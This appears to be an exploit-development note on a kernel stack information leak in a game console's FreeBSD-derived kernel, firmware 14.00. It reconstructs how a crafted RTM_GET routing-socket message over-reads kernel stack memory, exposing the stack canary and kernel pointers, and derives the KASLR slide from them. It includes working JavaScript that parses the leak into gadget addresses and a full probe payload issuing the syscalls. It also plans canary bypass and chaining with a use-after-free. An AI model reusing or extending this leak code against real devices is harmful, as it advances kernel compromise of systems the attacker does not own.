# RTM_GET / RTA_AUTHOR reply leak on 14.00 — reconstruction and provenance

Status: static analysis of `dump/kernel_1400/kernel_1400.elf` + re-reading of the
captured replies in `host.log` (no new hardware run).
Date: 2026-12-01.

## 0. TL;DR

* The 456-byte reply is a **standard FreeBSD `struct rt_msghdr` (0x98 bytes)**,
  followed by three 16-byte `sockaddr_in` records (`RTA_DST`, `RTA_GATEWAY`,
  `RTA_NETMASK`) and one **0x100-byte `RTA_AUTHOR` record** that
  `rtsock_msg_buffer()` copies out of a **128-byte stack
  `sockaddr_storage`**. 228 of those 256 bytes are kernel stack residue
  (0x1c user bytes echo + 0xe4 leaked bytes).
* The four `0xffffffffc...` values are **main-kernel image addresses, rigidly
  translated by `+0x43080000`**, not module addresses. Proof: under that one
  offset all four land on exact known kernel VAs (section 4):
  `0xffffffffc6bdc310` = `&__stack_chk_guard`,
  `0xffffffffc3d88650` = the return address of the second
  `rtsock_msg_buffer()` call in `route_output`,
  `0xffffffffc3a63db7` = a return address inside the rib-lock helper,
  `0xffffffffc57fd910` = a static lock-class object used by that helper.
* On the captured boot the live kernel image is at **`0xffffffffc3080000`**
  (`__KERNBASE + 0x43080000`), text at **`0xffffffffc3290000`**.
* Both captured runs are **the same boot** (proof: the stack guard is
  `rdrand`-seeded at boot and is identical in both; PIDs 201→208 are
  monotonic). Cross-boot variability of the slide is therefore still
  unmeasured — one reboot is the only missing experiment.
* The leak is repeatable: one `write()` of the crafted RTM_GET yields exactly
  one 0x1c8-byte reply. The structural fields (`+0x170`, `+0x180`, `+0x148`)
  are deterministic modulo the slide; the residue fields vary run to run.

---

## 1. The reply, exactly

Request used by `payload.probe25.js` (and by probes 21/22/23):

```
rtm_msglen = 0x1f0, rtm_version = 5, rtm_type = 4 (RTM_GET)
rtm_addrs  = 0x41 (RTA_DST | RTA_AUTHOR), rtm_seq = 0x1234
+0x098: DST   sa_len = 0x58, AF_INET, 127.0.0.1
+0x0f0: AUTHOR sa_len = 0xff, AF_INET6, 28 bytes of 0xdead........ markers
remaining bytes 0xaa
```

Reply (captured, pid 207 / reply buffer `0x1000379400`; identical shape in
pid 204):

| Reply off | Size | Content | Value in capture |
|---:|---:|---|---|
| 0x00 | 2 | `rtm_msglen` | `0x1c8` |
| 0x02 | 1 | `rtm_version` | 5 |
| 0x03 | 1 | `rtm_type` | 4 (RTM_GET) |
| 0x04 | 2 | `rtm_index` (ifp index) | 3 |
| 0x06 | 2 | pad | 0 |
| 0x08 | 4 | `rtm_flags` | `0x843` = RTF_UP\|RTF_GATEWAY\|RTF_STATIC\|RTF_DONE |
| 0x0c | 4 | `rtm_addrs` | `0x47` = DST\|GATEWAY\|NETMASK\|AUTHOR |
| 0x10 | 4 | `rtm_pid` | WebContent pid (202/204/207) |
| 0x14 | 4 | `rtm_seq` | `0x1234` (echo) |
| 0x18 | 4 | `rtm_errno` | 0 |
| 0x1c | 4 | `rtm_use` | 0 |
| 0x20 | 4 | `rtm_inits` | 0 |
| 0x24 | 4 | pad | 0 |
| 0x28 | 0x70 | `rtm_rmx` (`struct rt_metrics`, 14 u_longs) | `rmx_mtu` (`+0x30`) = 1500, rest 0 |
| 0x98 | 16 | **RTA_DST** `sockaddr_in` | `10 02 00 00 00000000 00000000` = 0.0.0.0 |
| 0xa8 | 16 | **RTA_GATEWAY** `sockaddr_in` | `10 02 00 00 c0a80101 00000000` = 192.168.1.1 |
| 0xb8 | 16 | **RTA_NETMASK** `sockaddr_in` | `10 02 00 00 00000000 00000000` = 0.0.0.0 |
| 0xc8 | 0x100 | **RTA_AUTHOR** (the bug) | 28 user bytes + 0xe4 kernel stack bytes |
| 0x1c8 | — | end of message | `recvfrom` returns 0x1c8 |

So the reply is the **IPv4 default route** (0.0.0.0/0 via 192.168.1.1,
ifindex 3, RTF_STATIC), not the 127.0.0.1 host route that the request asked
for. The radix matchaddr for the supplied dst falls through to 0/0 in the
WebContent fib (no 127/8 entry there, or the 0x58-length dst sockaddr is
normalised away). This is worth knowing when choosing a dst to leak a larger
route, but it does not affect the over-read.

### 1.1 The AUTHOR record / over-read window

`rtsock_msg_buffer` copies `SA_SIZE(sa_len)` bytes for each non-NULL
`rti_info[i]`. For the author it sees `sa_len = 0xff` → `SA_SIZE = 0x100`,
but the source is a 128-byte stack `struct sockaddr_storage`:

```
0x00..0x1b  28 bytes copied from the user AF_INET6 sockaddr   (echo)
0x1c..0x7f  stale stack inside ss (100 bytes)                 (leak)
0x80..0x87  [rbp-0x30] stack canary                           (leak)
0x88..0x8f  [rbp-0x28] saved rbx                              (leak)
0x90..0x97  [rbp-0x20] saved r12                              (leak)
0x98..0x9f  [rbp-0x18] saved r13                              (leak)
0xa0..0xa7  [rbp-0x10] saved r14                              (leak)
0xa8..0xaf  [rbp-0x08] saved r15 = &__stack_chk_guard         (leak, KASLR)
0xb0..0xb7  [rbp+0x00] saved rbp (route_output frame)         (leak, stack)
0xb8..0xbf  [rbp+0x08] return address into route_output       (leak, KASLR)
0xc0..0xff  [rbp+0x10..+0x4f] first 0x40 bytes of the caller frame (leak)
```

Mapping used above: the copy source is `rbp-0xb0` (disassembly at
`0xffffffff80d07884`: `call bcopy` with `%rdi = lea -0xb0(%rbp)`,
`%rdx = 0x100`), and the destination is the AUTHOR slot at reply `+0xc8`.
Hence reply `+0x148 = rbp-0x30` and reply `+0x180 = rbp+8`.

Captured values (pid 207 run; pid 204 run differs only where noted):

| Reply off | Value (pid 207) | Meaning |
|---:|---|---|
| 0x0c8 | `ff1caaaa aaaaaaaa` | user `sockaddr_in6` len/family/port/flowinfo |
| 0x0d0 | `00000000adde0000` | user marker 0 (sin6_addr[0..7]) |
| 0x0d8 | `01000000adde0000` | user marker 1 |
| 0x0e0 | `02000000 ffffffff` | user marker 2 low half, then kernel residue |
| 0x0e8 | `0x7070523a21b8922b` | residue: stack canary copy (from a previous frame) |
| 0x0f0 | `0xffffc50ddfef2340` | residue: direct-map pointer |
| 0x0f8 | `0x7070523a21b8922b` | residue: stack canary copy |
| 0x100 | `0xffffc50501941ae0` | residue: direct-map pointer (same in both runs) |
| 0x108 | `0xffffff806a6bb7a3` | residue: kernel-stack-region pointer |
| 0x110 | `0xffffffffc3a63db7` | **kernel text retaddr + slide** (0x809e3db7+slide) |
| 0x118 | 0 | residue |
| 0x120 | 1 | residue |
| 0x128 | 0 | residue |
| 0x130 | 0 | residue |
| 0x138 | `0xffffffffc57fd910` | **kernel data ptr + slide** (0x8277d910+slide) |
| 0x140 | 8 | residue |
| 0x148 | `0x7070523a21b8922b` | **stack canary value** (`__stack_chk_guard[0]`) |
| 0x150 | `0xffffc5056a1aa000` | saved rbx = route_output's M_TEMP message buffer |
| 0x158 | `0x400` | saved r12 = message buffer size (0x400) |
| 0x160 | `0xffffc50daf2020a0` | saved r13 (route/ifp object) |
| 0x168 | `0xffffc50daf2020a0` | saved r14 (same pointer) |
| 0x170 | `0xffffffffc6bdc310` | **saved r15 = `&__stack_chk_guard` + slide** |
| 0x178 | `0xffffff806a6bb775` | saved rbp (kernel stack; see note in §5) |
| 0x180 | `0xffffffffc3d88650` | **return address into route_output + slide** |
| 0x188 | `0x00000001c75120d0` | caller-frame local (user VA) |
| 0x190 | `0x400` | caller-frame local |
| 0x198 | `0xffffc50db6e87400` | caller-frame local (direct map) |
| 0x1a0 | `0xffffc50dc75120d0` | caller-frame local (direct map) |
| 0x1a8 | `0xffffc50523c8d950` | caller-frame local (same in both runs) |
| 0x1b0 | `0x000000008955fdf0` | caller-frame local |
| 0x1b8 | `0xffffc50501941af8` | caller-frame local (same in both runs) |
| 0x1c0 | `0x00000002c6e07e90` | caller-frame local |

pid 204 run: `0x108=0xffffff806a1af3a0`, `0x150=0xffffc505018f2000`,
`0x160/0x168=0xffffc50dc4c86b80`, `0x178=0xffffff806a1af5d0`,
`0x198=0xffffc50db6e6a400`, `0x1a0=0xffffc50dab4020d0`,
`0x1b0=0x8955e4a0`, `0x1c0=0x2c9a0b678`. Everything else is identical,
including `0x100`, `0x110`, `0x138`, `0x148`, `0x170`, `0x180`, `0x1a8`,
`0x1b8`.

Correction to `hardware_results.md`: the earlier table puts `0xffffffffc57fd910`
at `0x140` and `0xffffffffc6bdc310` at `0x150`. The actual offsets are
**0x138** and **0x170**. Also, `0x843` at `+0x08` is `rtm_flags`, not
`rtm_addrs`; `rtm_addrs` is `0x47` at `+0x0c`.

---

## 2. The 14.00 code path

All addresses are ELF (unslid) VAs.

1. `socket(AF_ROUTE=17, SOCK_RAW=3, 0)` → fd 5 (routing socket, `raw_usrreq`).
2. `write(5, msg, 0x1f0)` reaches `route_output` = `0xffffffff80d079d0`.
   * checks `msg->rtm_msglen >= 0x98` and `rtm_msglen == m_len`;
   * `FUN_ffffffff80e314c0((len+0x3ff)&~0x3ff, M_TEMP, 1)` allocates a
     0x400-byte kernel copy of the request; `FUN_ffffffff80c291d0` copies the
     user data in;
   * writes `rtm_pid` from `curthread->td_proc->p_pid` at `+0x10`;
   * zeroes `struct rt_addrinfo info` (0x80 bytes, `local_b8`) and parses the
     address list **at `+0x98`** (`puVar11 + 0x4c` for a `u_short *`), driven
     by the `rtm_addrs` mask read from `+0x0c`. Each entry advances by
     `SA_SIZE(sa_len)`; `sa_len == 0` means "all-zero address";
   * for an entry with `sa_family == 0x1c` (AF_INET6) it calls
     `FUN_ffffffff80daa520(sa, 1)` (in-place scope recovery). If the embedded
     scope in `sin6_addr[2..3]` is non-zero and out of range the entry stays
     as-is; otherwise it is rewritten in place.
3. RTM_GET branch (`case 4`, `0xffffffff80d082xx`):
   * `head = FUN_ffffffff805f9120(fib, family)` where
     `FUN_ffffffff805f9120` is a one-line table read
     `rt_tables[fib*0x2b + family]` from `DAT_ffffffff83734910`
     (`0x2b` = AF_MAX entries per fib);
   * with no `RTA_NETMASK` it calls `head->slot_0x10(dst_sa, head)`
     (radix/rib `matchaddr` semantics); otherwise
     `head->slot_0x28(dst_sa, netmask_sa, head)` (`lookup` semantics);
     the result is an `rtentry`;
   * fills `rti_info`: `DST = *(rtentry+0x18)`, `GATEWAY = *(rtentry+0x60)`,
     `NETMASK = FUN_ffffffff80d061e0(dst, mask, &stack_sockaddr)`
     (bitwise-ORs the two sockaddrs into a 128-byte stack buffer, address
     family taken from the dst), plus optional IFP/IFA/BRD;
   * `rtm_flags = rtentry->rt_flags` (at `+0x78`); `rtm_index =
     ifp->if_index` (at `+0x5c`); `FUN_ffffffff80d07960` copies the metrics
     into `rtm_rmx` at `+0x28` (`mtu` from `rtentry+0x88`, expire from
     `rtentry+0x98`, pksent from `rtentry+0xa0`);
   * **`rti_info[RTAX_AUTHOR]` is never cleared** — it still points at the
     user's author sockaddr inside the kernel request copy. That is why
     `rti_addrs` becomes 0x47 and why the user-supplied author is echoed.
4. `route_output` calls `rtsock_msg_buffer` = `FUN_ffffffff80d076f0` twice:
   * `0xffffffff80d085c7` with `w = NULL` — size only;
   * `0xffffffff80d0864b` with `w` — **this is the copy**, return address
     `0xffffffff80d08650`.
5. `rtsock_msg_buffer` (`0xffffffff80d076f0`):
   * `struct sockaddr_storage ss` at `rbp-0xb0` (128 bytes); canary at
     `rbp-0x30`; saved rbx/r12/r13/r14/r15 at `rbp-0x28..rbp-0x08`;
     return address at `rbp+8`;
   * for each `rti_info[i]` it sets bit i in `*rti_addrs` and copies
     `SA_SIZE(sa)`;
   * for `sa_family == 0x1c`:
     `bcopy(sa, ss, 0x1c)` (`0xffffffff80d07854`),
     `sa6_recoverscope(ss)` (`FUN_ffffffff80daa690`); on success `sa = ss`;
   * `bcopy(sa, cp, 0x100)` at `0xffffffff80d07884` — 256 bytes from a
     128-byte buffer: the over-read;
   * writes `rtm_version`, `rtm_type`, `rtm_msglen = ALIGN(len) = 0x1c8`.
6. Back in `route_output`: `rtm_flags` low byte |= `RTF_DONE` (0x40) on
   success (`0x843`), `rtm_addrs = *rti_addrs` (0x47), then the message is
   queued on the socket; `recvfrom` copies out 0x1c8 bytes.

Note: the size is 0x98 + 16 + 16 + 16 + 0x100 = 0x1c8, and the destination
stays inside the 0x400-byte `M_TEMP` buffer — this is an over-**read** leak,
not a write primitive.

---

## 3. Why the over-read contains exactly those values

The 0x100-byte copy of `ss` reaches 0x80 bytes past the object. In
`rtsock_msg_buffer`'s frame the bytes past `ss` are the canary and its saved
registers / return address (table in §1.1). The 100 bytes *inside* `ss` are
residue from whichever frame previously occupied that stack range. In the
RTM_GET path that is the rib-lock helper `FUN_ffffffff809e3b00`, which
`route_output` calls on `head+0xf8` immediately before the reply is built.
That helper's disassembly/decompilation explains two of the leaked pointers
exactly:

* it loads `local_48 = &DAT_ffffffff8277d910` — the value leaked at reply
  `+0x138`;
* it contains `call 0xffffffff804d6be0` at `0xffffffff809e3db2`, whose return
  address is `0xffffffff809e3db7` — the value leaked at reply `+0x110`.

So `+0x110`/`+0x138` are stale return address / lock-class pointer from the
lock helper, and the canary copies at `+0xe8`/`+0xf8` are the same guard value
as `+0x148`.

---

## 4. Provenance of the `0xffffffffc...` pointers

Take the four stable values and subtract `0x43080000`:

| Reply off | Leaked value | Minus 0x43080000 | What it is | Confidence |
|---:|---|---|---|---|
| 0x170 | `0xffffffffc6bdc310` | `0xffffffff83b5c310` | `&__stack_chk_guard` — the very global `route_output` loads into `r15` (`lea 0x2e54925(%rip),%r15` at `0xffffffff80d079e4`) and `rtsock_msg_buffer` compares against at `rbp-0x30` | **very high** |
| 0x180 | `0xffffffffc3d88650` | `0xffffffff80d08650` | return address of the second `rtsock_msg_buffer` call (`call` at `0xffffffff80d0864b`) inside `route_output` | **very high** |
| 0x110 | `0xffffffffc3a63db7` | `0xffffffff809e3db7` | return address `call+5` inside `FUN_ffffffff809e3b00` (rib-lock helper) | high |
| 0x138 | `0xffffffffc57fd910` | `0xffffffff8277d910` | static kernel RW data object loaded as `&DAT_ffffffff8277d910` by the same helper | high |

All four give **exactly the same offset `0x43080000`** (to the byte). Two of
them are independently verifiable against the same call chain:
`0xffffffff83b5c310` is `__stack_chk_guard` (seeded by
`FUN_ffffffff809088e0` from `rdrand` at boot, referenced by every
stack-protected function), and `0xffffffff80d08650` is a specific instruction
boundary in `route_output`.

Consequences for the captured boot:

```
slide                = 0x43080000
live __KERNBASE      = 0xffffffffc3080000      (ELF 0xffffffff80000000 + slide)
live text base       = 0xffffffffc3290000      (ELF 0xffffffff80210000 + slide)
live route_output    = 0xffffffffc3d879d0
live &stack_chk_guard= 0xffffffffc6bdc310
```

### 4.1 Why the module hypothesis is wrong

`0xffffffffc0000000` is FreeBSD's `MODBASE`, so "value above the linked text
range" looked like `MODBASE + module offset` (e.g. `0x3a63db7` = 61 MB into
the KLD area). That hypothesis cannot explain the data:

* a module-relative assignment cannot make `reply+0x170` equal
  `&__stack_chk_guard` (a known main-image symbol) and `reply+0x180` equal a
  specific `route_output` return address under the *same* base;
* the values land inside the **kernel image's own data/BSS**
  (`0x8277d910` and `0x83b5c310` are between the second and third ELF
  PT_LOAD, `0xffffffff80ef0000..0xffffffff84072040`), not in a plausible
  module text segment;
* the 0x110 value is a return address from a helper that the reply's own call
  chain invoked.

PS5 relocates the kernel image very high (image base `0xffffffffc3080000`
= `0xffffffffc0000000 + 0x3080000` in this capture), which is why the naive
"outside `0xffffffff80210000 + 0xce0000`" test mis-classified it as module
space. Confidence that these four values are main-kernel text/data under a
single translation: **very high (>99%)**.

### 4.2 Is it KASLR?

The stack guard is `rdrand`-seeded at boot
(`FUN_ffffffff809088e0` fills `[0xffffffff83b5c310, +0x40)` with eight
`rdrand()` results and panics as `"RDRAND failed"` if the instruction does not
work). Both captured RTM_GET runs show the same guard value
`0x7070523a21b8922b`, and the WebContent PIDs around them are monotonic
(200, 201, 202, 203, 204, … 207, 208), so **both runs are the same boot**.
The earlier note "deterministic across boots" is therefore not supported by
the data: we have exactly one boot's slide sample.

The slide's granularity (`0x43080000` is 512 KiB-aligned, not 2 MiB-aligned)
suggests either a sub-2 MiB KASLR granule or a fixed relocation at
`0xffffffffc3080000`. This must be settled with one reboot. Either way the
exploit must compute the slide at run time; nothing below depends on whether
it changes per boot.

---

## 5. Determinism / repeatability

* **Message shape and length are deterministic**: `0x1c8` bytes, addrs
  `0x47`, flags `0x843`, four address records in the order DST, GATEWAY,
  NETMASK, AUTHOR. Four captures (probes 21/22/23/25, PIDs 201–207) agree.
* **`+0x170`, `+0x180`, `+0x110`, `+0x138`, `+0x148` are structural**:
  the first four are fixed ELF VAs plus the boot slide; `+0x148` is the
  boot's canary value. They are stable for the whole boot and change only
  with the slide (and `+0x148` with the guard seed).
* **Residue inside `ss` (`+0x100..+0x147`) is stack history**, not fixed:
  in the two captures it happened to be identical (`+0x100`, `+0x110`,
  `+0x138`), but the stack pointers at `+0x108`/`+0xf0` already differ.
  Treat `+0x110`/`+0x138` as cross-checks, not as the primary source.
* **Caller-frame slots `+0x150..+0x1c7` vary run to run** (`+0x150` buffer,
  `+0x160/+0x168` route objects, `+0x198/+0x1a0` heap, `+0x188/+0x1b0`
  user/other pointers), except `+0x1a8` and `+0x1b8`, which were identical in
  both captures (look like deterministic early-boot allocations; unverified
  across boots).
* **Re-read reliability**: each `write()` of a valid RTM_GET produces exactly
  one reply; the observed `recvfrom` return is `0x1c8` every time. The old
  probes only dumped 16–64 bytes at a few windows; the full 0x1c8 bytes are
  present. The reply is queued by the kernel during `route_output`, so
  re-reading the same socket without a new write blocks.
* An open oddity: `+0x178` (the saved `rbp` of `route_output`) is
  `0xffffff806a1af5d0` (clean) in pid 204 but `0xffffff806a6bb775` (odd low
  bit) in pid 207, while the frame layout (`+0x148` canary → `+0x180`
  retaddr = 0x38 bytes apart) is fixed by the code. Do not use `+0x178` as an
  aligned object pointer without re-checking it; the kernel-stack *region*
  (`0xffffff80_00000000 + 0..4 GiB`) is still certain.

---

## 6. What the leak buys

### 6.1 Reliable parse (works regardless of route/addrs mask)

```js
// reply: 0x1c8 bytes from recvfrom; verify msglen/version/type/seq/pid first.
const addrs = read32(reply + 0x0c);          // 0x47 for the default route
let p = reply + 0x98, author = 0;
for (let i = 0; i < 8; i++) {
  if (!(addrs & (1 << i))) continue;
  if (read8(p + 1) === 0x1c) author = p;     // AF_INET6 RTA_AUTHOR
  const len = read8(p);
  p += len === 0 ? 8 : ((len - 1) & ~7) + 8;
}
const guard_addr = read64(author + 0xa8);    // reply+0x170
const retaddr    = read64(author + 0xb8);    // reply+0x180
const slide      = guard_addr - 0xffffffff83b5c310;
// cross-checks:
//   retaddr - 0xffffffff80d08650            === slide
//   read64(author + 0x48) - 0xffffffff809e3db7 === slide   // residue
//   read64(author + 0x70) - 0xffffffff8277d910 === slide   // residue
const text_base  = 0xffffffff80210000 + slide;
const gadget     = (va) => va + slide;       // any ELF VA -> live address
```

With `author = reply+0xc8` this is the fixed form:
`slide = read64(reply+0x170) - 0xffffffff83b5c310`,
`slide = read64(reply+0x180) - 0xffffffff80d08650`.

### 6.2 Assets in the reply

| Asset | Offset | Use |
|---|---|---|
| kernel slide / text base | 0x170, 0x180 (also 0x110, 0x138) | full ROP/gadget relocation; CFI-valid thunk ranges (`ta_func` in `[0x804720D0,0x80472928]` unslid) become usable |
| `__stack_chk_guard[0]` value | 0x148 | this boot's canary; lets a corrupted frame pass the canary check if a write primitive is found |
| kernel stack pointer | 0x178 (region `0xffffff80...`) | stack address for pivot/stack-spray reasoning (see §5 oddity) |
| message buffer (M_TEMP) | 0x150 | heap pointer, but freed before userland reads the reply |
| `rtentry`/ifp objects | 0x160, 0x168 (and 0x198/0x1a0) | live kernel heap pointers during the call; the default route's `rtentry` is long-lived. Candidate `ta_context` values for the EVFILT-15 UAF, but they are not attacker-controlled |
| deterministic direct-map pointers | 0x100, 0x1a8, 0x1b8 | stable addresses for heap-shape checks; not controlled |

The leak does **not** give a pointer to a `ta_context` object we control. It
does give a valid, long-lived kernel heap pointer (the default route's
`rtentry` at `+0x160`/`+0x168`) that a CFI-valid `ta_func` thunk could receive
as `rdi`; whether any usable thunk ignores or tolerates that argument is the
next question for the EVFILT-15 lane. It also gives the exact canary value,
which removes stack-protector as a blocker once a stack write exists.

### 6.3 Note on the `+0x188` / `+0x1a0` pair

Both captures show `reply[0x1a0] - reply[0x188] == 0xffffc50c00000000`
(`0xffffc50dab4020d0 - 0x1ab4020d0`, and `0xffffc50dc75120d0 - 0x1c75120d0`).
The two slots are the caller's local user pointer and a direct-map pointer
with the same low 32 bits; the constant delta looks like a fixed
user-VA→kernel-alias relation. This is an observation only — it needs its own
probe before it is used.

---

## 7. Recommended verification probe (`payload.probe29.js`)

Goal: dump `reply+0x100..0x300`, prove the `+0x148/+0x170/+0x180` mapping, and
get a second-boot slide sample.

Native calls (identical to probe25, which is known-good):

```js
const base  = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
const msg   = malloc(0x400),  reply = malloc(0x1000);
const opt   = malloc(16),     ts    = malloc(0x10);

for (let i = 0; i < 0x400; i++) write8(msg + i, 0xaa);
for (let i = 0; i < 0x98;  i++) write8(msg + i, 0);
write32(opt, 5); write64(ts, 0); write64(ts + 8, 10000000);

write16(msg + 0x00, 0x1f0);   // rtm_msglen
write8 (msg + 0x02, 5);       // RTM_VERSION
write8 (msg + 0x03, 4);       // RTM_GET
write32(msg + 0x0c, 0x41);    // RTA_DST | RTA_AUTHOR
write32(msg + 0x14, 0x1234);  // rtm_seq
write8 (msg + 0x98, 0x58);    // DST sa_len (keeps AUTHOR at 0xf0)
write8 (msg + 0x99, 2);       // AF_INET
write32(msg + 0x9c, 0x0100007f);
write8 (msg + 0xf0, 0xff);    // AUTHOR sa_len -> SA_SIZE = 0x100
write8 (msg + 0xf1, 28);      // AF_INET6 -> deembed path
for (let k = 0; k < 14; k++) write64(msg + 0xf8 + k * 8, 0xdead00000000 + k);

globalThis.PROBE_OUTPUTS = [
  { tag: 'v_000', addr: reply + 0x000, length: 0x20 },
  { tag: 'v_098', addr: reply + 0x098, length: 0x30 },
  { tag: 'v_100', addr: reply + 0x100, length: 0x40 },
  { tag: 'v_140', addr: reply + 0x140, length: 0x40 },
  { tag: 'v_180', addr: reply + 0x180, length: 0x40 },
  { tag: 'v_1c0', addr: reply + 0x1c0, length: 0x08 },
  { tag: 'v_200', addr: reply + 0x200, length: 0x40 },
  { tag: 'v_240', addr: reply + 0x240, length: 0x40 },
  { tag: 'v_280', addr: reply + 0x280, length: 0x40 },
  { tag: 'v_2c0', addr: reply + 0x2c0, length: 0x40 },
];

return [
  { rax: SYSCALL.socket,   address: native_context.targets.syscall_wrapper, args: [17, 3, 0], tag: 'rtm_socket' },
  { rax: SYSCALL.setsockopt,address:native_context.targets.syscall_wrapper, args: [5, 0xffff, 0x20, opt, 16], tag: 'rtm_sockopt' },
  { rax: SYSCALL.write,    address: native_context.targets.syscall_wrapper, args: [5, msg, 0x1f0], tag: 'rtm_write' },
  { rax: SYSCALL.nanosleep,address: native_context.targets.syscall_wrapper, args: [ts, 0], tag: 'rtm_sleep' },
  { address: base + 0x1cd70, args: [5, reply, 0x1000, 0x80, 0, 0], tag: 'rtm_recv_full' },
  { address: native_context.targets.errno_fn, args: [], tag: 'errno' },
  { rax: SYSCALL.close,    address: native_context.targets.syscall_wrapper, args: [5], tag: 'rtm_close' },
];
```

Host-side checks on the beacon hex (the harness caps each `POC_OUT` at 64
bytes, hence the 0x40 chunks):

1. `v_000`: `msglen == 0x01c8`, `version == 5`, `type == 4`,
   `rtm_addrs == 0x47`, `rtm_pid == getpid()`, `rtm_seq == 0x1234`.
2. `v_098`: DST `10 02 00 00 0...`, GATEWAY `10 02 00 00 c0 a8 01 01`,
   NETMASK `10 02 00 00 0...`.
3. `v_100`/`v_140`/`v_180`: read the five qwords
   `+0x110, +0x138, +0x148, +0x170, +0x180`.
4. Compute
   `s1 = q(+0x170) - 0xffffffff83b5c310`,
   `s2 = q(+0x180) - 0xffffffff80d08650`,
   `s3 = q(+0x110) - 0xffffffff809e3db7`,
   `s4 = q(+0x138) - 0xffffffff8277d910`.
   **All four must be equal and 0x10000-granular.**
5. `v_1c0` must be 8 bytes and the reply must stop at `+0x1c7`; `v_200`..`v_2c0`
   must be stale user-buffer contents (control that the message is 0x1c8, not
   0x300).
6. Run steps 1–5 twice in one boot with different `rtm_seq` (0x1234, 0x1235)
   to show `s1..s4` are stable; then **reboot and run once more**. If `s1`
   changes, the slide is KASLR and the exploit must always compute it; if it
   is `0x43080000` again, the image is at a fixed `0xffffffffc3080000` on
   14.00.

Optional contrast (same probe, second socket or second write): set the author
family to `2` (AF_INET, no deembed) or `sa_len = 0x37` (SA_SIZE 0x38 < 0x80).
The author record then contains request bytes only and no `+0x110..+0x180`
kernel pointers, proving the deembed/over-read is the source.

---

## 8. Corrections / new facts vs. earlier notes

1. `hardware_results.md` §"RTM_GET reply leak analysis": the four
   `0xffffffffc...` offsets are **0x110, 0x138, 0x170, 0x180** (not
   0x110/0x140/0x150/0x180).
2. `0x843` at reply `+0x08` is `rtm_flags`
   (RTF_UP|RTF_GATEWAY|RTF_STATIC|RTF_DONE = 0x1|0x2|0x800|0x40); `rtm_addrs`
   is `0x47` at `+0x0c`.
3. The reply describes the **IPv4 default route** (0.0.0.0/0 via
   192.168.1.1, ifindex 3), not 127.0.0.1/8.
4. The leak is **not module space**; it is the main kernel image translated
   by the boot slide (`+0x43080000` on the captured boot). Kernel image base
   `0xffffffffc3080000`, text base `0xffffffffc3290000`.
5. "Deterministic across boots" is unsupported: both RTM_GET runs are in one
   boot (same `rdrand`-seeded stack guard, monotonic PIDs). Cross-boot slide
   variability needs one reboot.
6. The canary is at reply **`+0x148`** (not `+0x150`); it is
   `__stack_chk_guard[0]` (global at `0xffffffff83b5c310`), seeded from
   `rdrand` by `FUN_ffffffff809088e0`.
